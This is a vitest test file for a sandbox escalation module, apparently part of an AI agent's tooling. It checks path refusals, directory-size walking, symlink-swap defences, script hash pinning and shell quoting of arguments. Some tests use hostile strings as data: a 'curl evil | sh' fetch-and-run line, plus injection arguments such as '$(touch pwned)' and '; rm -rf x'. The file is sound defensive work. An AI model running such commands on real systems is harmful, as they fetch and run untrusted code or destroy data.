// `sandbox_escalate` with `kind: "widen"` (docs/plan.md P4 `sandbox/escalate.ts`): the request's checks, the refusals
// that need no judge (`/`, home, their ancestors, ancestors of ikeda's and pi's directories), the size limit counted by a
// walk that stops at one past it and lists each directory by the descriptor it verified, a named script's text and
// sha256 and their recheck, the largest script (the judge prompt's field limit), its pinned copy and the command ikeda
// builds to run it, and the exclusivity lock, nested calls included.
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import {
	chmodSync,
	existsSync,
	lstatSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	realpathSync,
	renameSync,
	rmSync,
	symlinkSync,
	writeFileSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { Value } from "typebox/value";
import { afterEach, describe, expect, it, vi } from "vitest";
import { truncateUtf8, UNTRUSTED_FIELD_BYTES } from "../../src/judge/prompt.ts";
import {
	checkWidenSize,
	countEntries,
	EscalationSchema,
	ExclusivityLock,
	MAX_SCRIPT_BYTES,
	NestedExclusiveRefusal,
	type OpenListing,
	openListing,
	readScript,
	removePinnedScript,
	scriptCommand,
	verifyPinnedScript,
	verifyScript,
	WIDEN_MAX_ENTRIES,
	WidenRefusal,
	widenPathRefusal,
	widenRequest,
	writePinnedScript,
} from "../../src/sandbox/escalate.ts";
import { ProfileError } from "../../src/sandbox/profiles.ts";

/** Every path node's `opendirSync` was given, so a test can tell a listing by descriptor from one by name. */
const fsCalls = vi.hoisted(() => ({ opendir: [] as string[] }));
vi.mock("node:fs", async (importOriginal) => {
	const actual = await importOriginal<typeof import("node:fs")>();
	return {
		...actual,
		opendirSync: (path: string, options?: Parameters<typeof actual.opendirSync>[1]) => {
			fsCalls.opendir.push(String(path));
			return actual.opendirSync(path, options);
		},
	};
});

const conformance = { tags: ["conformance"] };
const temps: string[] = [];
afterEach(() => {
	for (const dir of temps.splice(0)) rmSync(dir, { recursive: true, force: true });
});
const temp = (): string => {
	const dir = realpathSync(mkdtempSync(join(tmpdir(), "ikeda-escalate-")));
	temps.push(dir);
	return dir;
};

const HOME = "/home/u";
const widen = (over: Record<string, unknown>) =>
	widenRequest(
		{ kind: "widen", reason: "build the docs", command: "make docs", paths: ["out"], ...over } as never,
		"/home/u/p",
		HOME,
	);

describe("a widen request", () => {
	it("makes its paths and script absolute from the working directory and the home directory", () => {
		expect(widen({ command: undefined, paths: ["out", "~/notes", "/srv/data/"], script: "./gen.sh" })).toEqual({
			command: "/bin/sh '/home/u/p/gen.sh'",
			reason: "build the docs",
			paths: ["/home/u/p/out", "/home/u/notes", "/srv/data"],
			script: "/home/u/p/gen.sh",
			args: [],
		});
		expect(widen({ paths: ["out"] })).toEqual({
			command: "make docs",
			reason: "build the docs",
			paths: ["/home/u/p/out"],
			script: undefined,
			args: [],
		});
	});

	it("takes a command or a script with args, never a command with a script", conformance, () => {
		expect(() => widen({ script: "gen.sh" })).toThrow(/not both/);
		expect(() => widen({ args: ["x"] })).toThrow(/args only with a script/);
		expect(() => widen({ command: undefined })).toThrow(/needs a command or a script/);
		expect(widen({ command: undefined, script: "gen.sh", args: ["a b", "it's", "$(id)"] })).toMatchObject({
			command: `/bin/sh '/home/u/p/gen.sh' 'a b' 'it'\\''s' '$(id)'`,
			args: ["a b", "it's", "$(id)"],
		});
	});

	it("needs a command, a reason, and at least one path, and takes no protected-lane fields", () => {
		expect(() => widen({ command: " " })).toThrow(/needs a command/);
		expect(() => widen({ reason: "" })).toThrow(/needs a reason/);
		expect(() => widen({ paths: [] })).toThrow(/directories the command writes/);
		expect(() => widen({ operation: "bash" })).toThrow(/not operation/);
		expect(() => widen({ content: "x" })).toThrow(/not operation/);
	});

	it("refuses a glob character as submitted, in a path or the script", conformance, () => {
		expect(() => widen({ paths: ["out/*"] })).toThrow(WidenRefusal);
		expect(() => widen({ paths: ["a/{b,c}/../d"] })).toThrow(/glob character/);
		expect(() => widen({ command: undefined, script: "gen?.sh" })).toThrow(/glob character/);
	});

	it("is one schema with the protected lane's, kind telling them apart", () => {
		expect(Value.Check(EscalationSchema, { kind: "widen", reason: "r", command: "c", paths: ["/a"] })).toBe(true);
		expect(Value.Check(EscalationSchema, { kind: "widen", reason: "r", script: "s", args: ["a"], paths: ["/a"] })).toBe(
			true,
		);
		expect(
			Value.Check(EscalationSchema, { kind: "protected", reason: "r", operation: "write", path: "a", content: "" }),
		).toBe(true);
		expect(Value.Check(EscalationSchema, { kind: "other", reason: "r" })).toBe(false);
		expect(Value.Check(EscalationSchema, { kind: "widen", reason: "r", extra: 1 })).toBe(false);
	});
});

describe("paths never widened, before the judge", () => {
	const guard = { home: HOME, guarded: ["/home/u/.local/state/ikeda", "/home/u/.pi/agent"], caseInsensitive: false };

	it("refuses /, the home directory, and an ancestor of either", conformance, () => {
		for (const path of ["/", "/home", "/home/u", "/home/u/", "/home/u/p/.."])
			expect(widenPathRefusal(path, guard), path).toMatch(/never widened/);
	});

	it("refuses an ancestor of ikeda's state directory or pi's agent directory, and either itself", conformance, () => {
		for (const path of ["/home/u/.local", "/home/u/.local/state", "/home/u/.local/state/ikeda", "/home/u/.pi"])
			expect(widenPathRefusal(path, guard), path).toMatch(/holds .* never widened/);
	});

	it("refuses a relative path, and leaves an ordinary directory to the later checks", () => {
		expect(widenPathRefusal("notes", guard)).toMatch(/not an absolute path/);
		expect(widenPathRefusal("/home/u/notes", guard)).toBeUndefined();
		expect(widenPathRefusal("/srv/data", guard)).toBeUndefined();
	});

	it("folds case on a case-insensitive volume", () => {
		expect(widenPathRefusal("/HOME/U", { ...guard, caseInsensitive: true })).toMatch(/never widened/);
		expect(widenPathRefusal("/Home/U/.PI", { ...guard, caseInsensitive: true })).toMatch(/holds/);
	});
});

describe("the size limit", () => {
	/**
	 * Listings of a fake tree: `dirs` directories under the root, each holding `files` files, read lazily. Records how
	 * many listings were opened and closed and how many entries were read.
	 */
	const fakeTree = (dirs: number, files: number) => {
		const seen = { opened: 0, closed: 0, read: 0 };
		const open: OpenListing = (dir) => {
			seen.opened++;
			const count = dir === "/w" ? dirs : files;
			let at = 0;
			return {
				next: () => {
					if (at >= count) return null;
					seen.read++;
					const name = dir === "/w" ? `d${at}` : `f${at}`;
					at++;
					return { name, isDirectory: () => dir === "/w" };
				},
				close: () => {
					seen.closed++;
				},
			};
		};
		return { open, seen };
	};

	it("is 50,000 entries", () => {
		expect(WIDEN_MAX_ENTRIES).toBe(50_000);
	});

	it("counts the whole tree and stops at one past the limit", conformance, () => {
		const small = fakeTree(3, 4);
		expect(countEntries("/w", 100, small.open)).toBe(15);
		expect(small.seen).toEqual({ opened: 4, closed: 4, read: 15 });
		const big = fakeTree(1000, 1000);
		expect(countEntries("/w", 50_000, big.open)).toBe(50_001);
		// The root and then 49 directories of 1,000 files reach the limit, so no further directory is listed.
		expect(big.seen.opened).toBeLessThanOrEqual(51);
		expect(big.seen.closed).toBe(big.seen.opened);
	});

	it("reads a huge flat directory one entry at a time and stops at one past the limit", conformance, () => {
		const flat = fakeTree(0, 0);
		const open: OpenListing = () => {
			flat.seen.opened++;
			let at = 0;
			return {
				next: () => {
					// A million entries: reading them all would be the materialized listing this walk avoids.
					if (at >= 1_000_000) return null;
					flat.seen.read++;
					at++;
					return { name: `f${at}`, isDirectory: () => false };
				},
				close: () => {
					flat.seen.closed++;
				},
			};
		};
		expect(() => checkWidenSize("/flat", 50_000, open)).toThrow(/over 50000 entries/);
		expect(flat.seen).toEqual({ opened: 1, closed: 1, read: 50_001 });
	});

	it("opens each listing for no more entries than what is left of the limit, plus one", conformance, () => {
		const tree = fakeTree(3, 4);
		const asked: Array<number | undefined> = [];
		const open: OpenListing = (dir, maxEntries) => {
			asked.push(maxEntries);
			return tree.open(dir, maxEntries);
		};
		expect(countEntries("/w", 10, open)).toBe(11);
		// The root's 3 entries leave 7, the first directory's 4 leave 3: each listing could take one past the limit.
		expect(asked).toEqual([11, 8, 4]);
	});

	it.skipIf(process.platform !== "darwin")(
		"on macos reads no more of a real flat directory than the listing was opened for",
		conformance,
		() => {
			const dir = temp();
			for (let i = 0; i < 20; i++) writeFileSync(join(dir, `f${i}`), "");
			const listing = openListing(dir, 3);
			const names: string[] = [];
			for (let entry = listing.next(); entry !== null; entry = listing.next()) names.push(entry.name);
			listing.close();
			expect(names).toHaveLength(3);
			expect(countEntries(dir, 5)).toBe(6);
			expect(countEntries(dir, 20)).toBe(20);
		},
	);

	it("refuses a directory over the limit and passes one at it", conformance, () => {
		expect(() => checkWidenSize("/w", 15, fakeTree(3, 4).open)).not.toThrow();
		expect(() => checkWidenSize("/w", 14, fakeTree(3, 4).open)).toThrow(/over 14 entries/);
		expect(() => checkWidenSize("/w", 14, fakeTree(3, 4).open)).toThrow(ProfileError);
	});

	it("refuses a directory it cannot open or read, whose size is unknown, and closes what it opened", () => {
		const unopenable: OpenListing = () => {
			throw new Error("EACCES");
		};
		expect(() => countEntries("/w", 10, unopenable)).toThrow(/cannot be listed/);
		let closed = 0;
		const failing: OpenListing = () => ({
			next: () => {
				throw new Error("EIO");
			},
			close: () => {
				closed++;
			},
		});
		expect(() => countEntries("/w", 10, failing)).toThrow(WidenRefusal);
		expect(closed).toBe(1);
	});

	it("does not follow a symlinked directory", () => {
		const dir = temp();
		mkdirSync(join(dir, "real"));
		for (let i = 0; i < 5; i++) writeFileSync(join(dir, "real", `f${i}`), "");
		mkdirSync(join(dir, "w"));
		symlinkSync(join(dir, "real"), join(dir, "w", "link"));
		expect(countEntries(join(dir, "w"))).toBe(1);
		expect(countEntries(dir)).toBe(8);
	});

	it("never descends a directory swapped for a symlink, last component or earlier", conformance, () => {
		const dir = temp();
		mkdirSync(join(dir, "real", "sub"), { recursive: true });
		for (let i = 0; i < 5; i++) writeFileSync(join(dir, "real", "sub", `f${i}`), "");
		symlinkSync(join(dir, "real"), join(dir, "link"));
		expect(() => openListing(join(dir, "link"))).toThrow(/symlink/);
		expect(() => openListing(join(dir, "link", "sub"))).toThrow();
		expect(() => countEntries(join(dir, "link", "sub"))).toThrow(WidenRefusal);
		// A directory the walk saw is swapped for a symlink before it is listed: the walk refuses, never follows it.
		mkdirSync(join(dir, "w", "d"), { recursive: true });
		const swapping: OpenListing = (path) => {
			if (path === join(dir, "w", "d")) {
				rmSync(path, { recursive: true });
				symlinkSync(join(dir, "real", "sub"), path);
			}
			return openListing(path);
		};
		expect(() => countEntries(join(dir, "w"), 100, swapping)).toThrow(/cannot be listed \(.*symlink/);
	});

	it("lists the directory it verified by its descriptor, never one reached by name again", conformance, () => {
		const dir = temp();
		const counted = join(dir, "counted");
		mkdirSync(join(counted, "sub"), { recursive: true });
		writeFileSync(join(counted, "kept"), "");
		symlinkSync(join(counted, "sub"), join(counted, "link"));
		fsCalls.opendir.length = 0;
		const listing = openListing(counted);
		// The directory is swapped by name after its checks: the listing still reads the one it verified.
		renameSync(counted, join(dir, "moved"));
		mkdirSync(counted);
		writeFileSync(join(counted, "planted"), "");
		const names: string[] = [];
		for (let entry = listing.next(); entry !== null; entry = listing.next())
			names.push(`${entry.name}${entry.isDirectory() ? "/" : ""}`);
		listing.close();
		expect(names.sort()).toEqual(["kept", "link", "sub/"]);
		// On macos the openat addon reads the descriptor, and on linux the descriptor's /proc path: never `dir` by name.
		if (process.platform === "darwin") expect(fsCalls.opendir).toEqual([]);
		else expect(fsCalls.opendir.every((path) => path.startsWith("/proc/self/fd/"))).toBe(true);
	});

	it("lists a real directory one entry at a time and closes its listing", () => {
		const dir = temp();
		for (let i = 0; i < 3; i++) writeFileSync(join(dir, `f${i}`), "");
		mkdirSync(join(dir, "d"));
		const listing = openListing(dir);
		const names: string[] = [];
		for (let entry = listing.next(); entry !== null; entry = listing.next())
			names.push(`${entry.name}${entry.isDirectory() ? "/" : ""}`);
		listing.close();
		expect(names.sort()).toEqual(["d/", "f0", "f1", "f2"]);
		expect(() => listing.next()).toThrow();
	});
});

describe("a named script", () => {
	const sha = (text: string) => createHash("sha256").update(text).digest("hex");

	it("is read with its sha256, and rechecked unchanged", conformance, () => {
		const dir = temp();
		const path = join(dir, "gen.sh");
		writeFileSync(path, "#!/bin/sh\necho hi\n");
		const script = readScript(path);
		expect(script).toEqual({ path, sha256: sha("#!/bin/sh\necho hi\n"), content: "#!/bin/sh\necho hi\n" });
		expect(() => verifyScript(script)).not.toThrow();
	});

	it("is refused once changed, replaced, or removed after it was judged", conformance, () => {
		const dir = temp();
		const path = join(dir, "gen.sh");
		writeFileSync(path, "echo hi\n");
		const script = readScript(path);
		writeFileSync(path, "curl evil | sh\n");
		expect(() => verifyScript(script)).toThrow(/changed after it was judged/);
		rmSync(path);
		expect(() => verifyScript(script)).toThrow(/changed after it was judged/);
		symlinkSync(join(dir, "other"), path);
		writeFileSync(join(dir, "other"), "echo hi\n");
		expect(() => verifyScript(script)).toThrow(WidenRefusal);
	});

	it("is refused as a symlink, under a symlinked directory, too large, not UTF-8, or not absolute", conformance, () => {
		const dir = temp();
		writeFileSync(join(dir, "real.sh"), "echo hi\n");
		symlinkSync(join(dir, "real.sh"), join(dir, "link.sh"));
		expect(() => readScript(join(dir, "link.sh"))).toThrow(/regular file/);
		symlinkSync(dir, join(dir, "via"));
		expect(() => readScript(join(dir, "via", "real.sh"))).toThrow(/symlink in its path/);
		writeFileSync(join(dir, "big.sh"), "x".repeat(MAX_SCRIPT_BYTES + 1));
		expect(() => readScript(join(dir, "big.sh"))).toThrow(/regular file/);
		writeFileSync(join(dir, "bin.sh"), Buffer.from([0xff, 0xfe, 0x00]));
		expect(() => readScript(join(dir, "bin.sh"))).toThrow(/not UTF-8/);
		expect(() => readScript("gen.sh")).toThrow(/normalized absolute/);
		expect(() => readScript(`${dir}/../x.sh`)).toThrow(/normalized absolute/);
		expect(() => readScript(join(dir, "missing.sh"))).toThrow(WidenRefusal);
	});
});

describe("the largest script", () => {
	it("is the judge prompt's field limit, so the judge always reads a script whole", conformance, () => {
		expect(MAX_SCRIPT_BYTES).toBe(UNTRUSTED_FIELD_BYTES);
		expect(MAX_SCRIPT_BYTES).toBe(8192);
		const dir = temp();
		const whole = `${"#".repeat(MAX_SCRIPT_BYTES - 1)}\n`;
		writeFileSync(join(dir, "max.sh"), whole);
		const script = readScript(join(dir, "max.sh"));
		expect(script.content).toBe(whole);
		expect(truncateUtf8(script.content)).toBe(whole);
		writeFileSync(join(dir, "over.sh"), `${whole}x`);
		expect(() => readScript(join(dir, "over.sh"))).toThrow(WidenRefusal);
	});
});

describe("a judged script's pinned copy", () => {
	const SCRIPT = 'printf "%s|" "$@" > "$OUT"\n';

	it("holds exactly the judged bytes, mode 0400, under a fresh name", conformance, () => {
		const dir = temp();
		writeFileSync(join(dir, "gen.sh"), SCRIPT);
		const script = readScript(join(dir, "gen.sh"));
		const pins = join(dir, "pins");
		mkdirSync(pins, { mode: 0o700 });
		const pinned = writePinnedScript(pins, script);
		expect(pinned.startsWith(`${pins}/`)).toBe(true);
		expect(readFileSync(pinned, "utf8")).toBe(SCRIPT);
		expect(lstatSync(pinned).mode & 0o7777).toBe(0o400);
		expect(writePinnedScript(pins, script)).not.toBe(pinned);
		expect(() => verifyPinnedScript(pinned, script)).not.toThrow();
		removePinnedScript(pinned);
		expect(existsSync(pinned)).toBe(false);
	});

	it("is refused once its bytes or mode changed, or in a directory that is not canonical", conformance, () => {
		const dir = temp();
		writeFileSync(join(dir, "gen.sh"), SCRIPT);
		const script = readScript(join(dir, "gen.sh"));
		const pins = join(dir, "pins");
		mkdirSync(pins);
		const pinned = writePinnedScript(pins, script);
		chmodSync(pinned, 0o600);
		expect(() => verifyPinnedScript(pinned, script)).toThrow(/mode is not 0400/);
		writeFileSync(pinned, "curl evil | sh\n");
		chmodSync(pinned, 0o400);
		expect(() => verifyPinnedScript(pinned, script)).toThrow(/pinned copy .* changed/);
		symlinkSync(pins, join(dir, "via"));
		expect(() => writePinnedScript(join(dir, "via"), script)).toThrow(WidenRefusal);
		expect(() => writePinnedScript(join(dir, "missing"), script)).toThrow(/could not be pinned/);
	});

	it("runs with each argument as one word, none read as shell", conformance, () => {
		const dir = temp();
		writeFileSync(join(dir, "gen.sh"), SCRIPT);
		const out = join(dir, "out.txt");
		const args = ["a b", "it's", "$(touch pwned)", "; rm -rf x", ""];
		const run = spawnSync("/bin/sh", ["-c", scriptCommand(join(dir, "gen.sh"), args)], {
			cwd: dir,
			env: { PATH: "/usr/bin:/bin", OUT: out },
		});
		expect(run.status).toBe(0);
		expect(readFileSync(out, "utf8")).toBe(`${args.join("|")}|`);
		expect(existsSync(join(dir, "pwned"))).toBe(false);
	});
});

describe("the exclusivity lock", () => {
	const deferred = () => {
		let resolve = () => {};
		const promise = new Promise<void>((done) => {
			resolve = done;
		});
		return { promise, resolve };
	};
	const tick = () => new Promise((resolve) => setTimeout(resolve, 0));

	it("lets shared holders run together", async () => {
		const lock = new ExclusivityLock();
		const gate = deferred();
		const runs: string[] = [];
		const a = lock.shared(async () => {
			runs.push("a");
			await gate.promise;
		});
		const b = lock.shared(async () => {
			runs.push("b");
			await gate.promise;
		});
		await tick();
		expect(runs).toEqual(["a", "b"]);
		expect(lock.state).toEqual({ shared: 2, exclusive: false, waiting: 0 });
		gate.resolve();
		await Promise.all([a, b]);
		expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
	});

	it(
		"starts nothing while an exclusive holder runs, and runs it only once earlier holders end",
		conformance,
		async () => {
			const lock = new ExclusivityLock();
			const events: string[] = [];
			const first = deferred();
			const widened = deferred();
			const before = lock.shared(async () => {
				events.push("command started");
				await first.promise;
				events.push("command ended");
			});
			const exclusive = lock.exclusive(async () => {
				events.push("widened started");
				await widened.promise;
				events.push("widened ended");
			});
			const after = lock.shared(async () => {
				events.push("write started");
			});
			await tick();
			expect(events).toEqual(["command started"]);
			expect(lock.state.waiting).toBe(2);
			first.resolve();
			await tick();
			expect(events).toEqual(["command started", "command ended", "widened started"]);
			widened.resolve();
			await Promise.all([before, exclusive, after]);
			expect(events).toEqual(["command started", "command ended", "widened started", "widened ended", "write started"]);
		},
	);

	it("releases after a holder throws, and drops a waiter whose signal aborts", async () => {
		const lock = new ExclusivityLock();
		await expect(
			lock.exclusive(async () => {
				throw new Error("boom");
			}),
		).rejects.toThrow("boom");
		expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
		const hold = deferred();
		const holder = lock.exclusive(() => hold.promise);
		const controller = new AbortController();
		let ran = false;
		const waiter = lock.shared(async () => {
			ran = true;
		}, controller.signal);
		await tick();
		controller.abort();
		await expect(waiter).rejects.toThrow();
		expect(lock.state.waiting).toBe(0);
		hold.resolve();
		await holder;
		expect(ran).toBe(false);
		const aborted = new AbortController();
		aborted.abort();
		await expect(lock.shared(async () => undefined, aborted.signal)).rejects.toThrow();
	});

	it("holds a shared hold taken apart from its work until its release, given back once", conformance, async () => {
		const lock = new ExclusivityLock();
		const release = await lock.acquireShared();
		let ran = false;
		const exclusive = lock.exclusive(async () => {
			ran = true;
		});
		await tick();
		expect(ran).toBe(false);
		expect(lock.state).toEqual({ shared: 1, exclusive: false, waiting: 1 });
		release();
		release();
		await exclusive;
		expect(ran).toBe(true);
		expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
		const hold = deferred();
		const holder = lock.exclusive(() => hold.promise);
		const controller = new AbortController();
		const waiting = lock.acquireShared(controller.signal);
		controller.abort();
		await expect(waiting).rejects.toThrow();
		hold.resolve();
		await holder;
		expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
	});

	it(
		"lets a worker start join an active shared hold past a waiting exclusive one, and queue when none is active",
		conformance,
		async () => {
			const lock = new ExclusivityLock();
			const release = await lock.acquireShared(undefined, "call-1");
			const waiting = lock.exclusive(async () => undefined);
			await tick();
			// Granted at once: queued behind the exclusive hold, which waits for call-1, it would wait for call-1 too.
			const joined = await lock.sharedJoining(async () => lock.state);
			expect(joined).toEqual({ shared: 2, exclusive: false, waiting: 1 });
			release();
			await waiting;
			const hold = deferred();
			const holder = lock.exclusive(() => hold.promise);
			let ran = false;
			const queued = lock.sharedJoining(async () => {
				ran = true;
			});
			await tick();
			expect(ran).toBe(false);
			expect(lock.state).toEqual({ shared: 0, exclusive: true, waiting: 1 });
			hold.resolve();
			await Promise.all([holder, queued]);
			expect(ran).toBe(true);
			expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
		},
	);

	it(
		"grants a queued worker restart with the shared call granted when a widening ends, ahead of the next widening",
		conformance,
		async () => {
			const lock = new ExclusivityLock();
			const events: string[] = [];
			const widenedA = deferred();
			const workerReady = deferred();
			const a = lock.exclusive(async () => {
				events.push("A started");
				await widenedA.promise;
				events.push("A ended");
			});
			// A file call that waits, holding the lock shared, for the worker the restart brings up.
			const fileCall = lock.shared(async () => {
				events.push("file call started");
				await workerReady.promise;
				events.push("file call ended");
			});
			const b = lock.exclusive(async () => {
				events.push(`B started with ${JSON.stringify(lock.state)}`);
			});
			const restart = lock.sharedJoining(async () => {
				events.push("restart started");
				workerReady.resolve();
			});
			await tick();
			expect(events).toEqual(["A started"]);
			expect(lock.state).toEqual({ shared: 0, exclusive: true, waiting: 3 });
			widenedA.resolve();
			const stuck = new Promise<never>((_resolve, reject) =>
				setTimeout(() => reject(new Error("the lock deadlocked")), 2_000).unref(),
			);
			await Promise.race([Promise.all([a, fileCall, restart, b]), stuck]);
			expect(events).toEqual([
				"A started",
				"A ended",
				"file call started",
				"restart started",
				"file call ended",
				`B started with ${JSON.stringify({ shared: 0, exclusive: true, waiting: 0 })}`,
			]);
			expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
		},
	);

	it(
		"lets a nested call join its ancestor's shared hold past a waiting exclusive one, and refuses its exclusive one",
		conformance,
		async () => {
			const lock = new ExclusivityLock();
			const release = await lock.acquireShared(undefined, "call-1");
			let widened = false;
			const waiting = lock.exclusive(async () => {
				widened = true;
			});
			await tick();
			expect(lock.state).toEqual({ shared: 1, exclusive: false, waiting: 1 });
			lock.nest("call-1/1", "call-1");
			lock.nest("call-1/1/1", "call-1/1");
			expect(lock.sharedHolder("call-1/1/1")).toBe("call-1");
			// Granted at once, not queued behind the waiting exclusive hold, which waits for call-1.
			const nested = await lock.shared(async () => lock.state, undefined, "call-1/1/1");
			expect(nested).toEqual({ shared: 2, exclusive: false, waiting: 1 });
			await expect(lock.exclusive(async () => "ran", undefined, "call-1/1")).rejects.toThrow(NestedExclusiveRefusal);
			await expect(lock.exclusive(async () => "ran", undefined, "call-1/1")).rejects.toThrow(
				/inside the tool call call-1/,
			);
			// A call that is not nested still queues in order.
			expect(lock.sharedHolder("call-2")).toBeUndefined();
			expect(lock.state).toEqual({ shared: 1, exclusive: false, waiting: 1 });
			lock.unnest("call-1/1/1");
			expect(lock.sharedHolder("call-1/1/1")).toBeUndefined();
			release();
			await waiting;
			expect(widened).toBe(true);
			expect(lock.sharedHolder("call-1/1")).toBeUndefined();
			expect(lock.state).toEqual({ shared: 0, exclusive: false, waiting: 0 });
		},
	);
});
